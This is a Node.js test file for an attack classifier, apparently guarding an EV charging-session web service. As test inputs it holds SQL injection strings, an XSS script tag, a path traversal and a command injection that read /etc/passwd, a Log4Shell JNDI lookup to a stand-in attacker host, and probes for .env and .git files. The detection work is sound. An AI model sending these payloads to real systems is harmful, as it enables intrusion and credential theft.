'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { classifyHttp, classifyText } = require('../src/classify');

test('detects common injection payloads, including encoded ones', () => {
  assert.ok(classifyText("id=1' OR '1'='1").includes('sqli'));
  assert.ok(classifyText('q=1%20UNION%20SELECT%20username,password%20FROM%20users').includes('sqli'));
  assert.ok(classifyText('name=<script>alert(1)</script>').includes('xss'));
  assert.ok(classifyText('file=..%2f..%2fetc%2fpasswd').includes('path-traversal'));
  assert.ok(classifyText('host=127.0.0.1;cat /etc/passwd').includes('command-injection'));
  assert.ok(classifyText('${jndi:ldap://attacker.invalid/a}').includes('log4shell'));
});

test('does not tag ordinary charging requests', () => {
  const tags = classifyHttp({
    path: '/api/sessions/start',
    body: '{"customer_name":"Ana","license_plate":"AA-11-BB","car_make_id":1,"car_model_id":2,"minutes":60}',
    ua: 'Mozilla/5.0',
  });
  assert.deepEqual(tags, []);
});

test('tags probes for sensitive files and the client type', () => {
  assert.ok(classifyHttp({ path: '/.env', ua: 'Mozilla/5.0' }).includes('sensitive-file'));
  assert.ok(classifyHttp({ path: '/.git/config', ua: 'Mozilla/5.0' }).includes('sensitive-file'));
  assert.ok(classifyHttp({ path: '/', ua: 'sqlmap/1.8' }).includes('scanner'));
  assert.ok(classifyHttp({ path: '/', ua: 'curl/8.5.0' }).includes('scripted-client'));
  assert.ok(classifyHttp({ path: '/', ua: '' }).includes('no-user-agent'));
  assert.ok(classifyHttp({ path: '/steve/manager', ua: 'Mozilla/5.0' }).includes('csms-probe'));
});
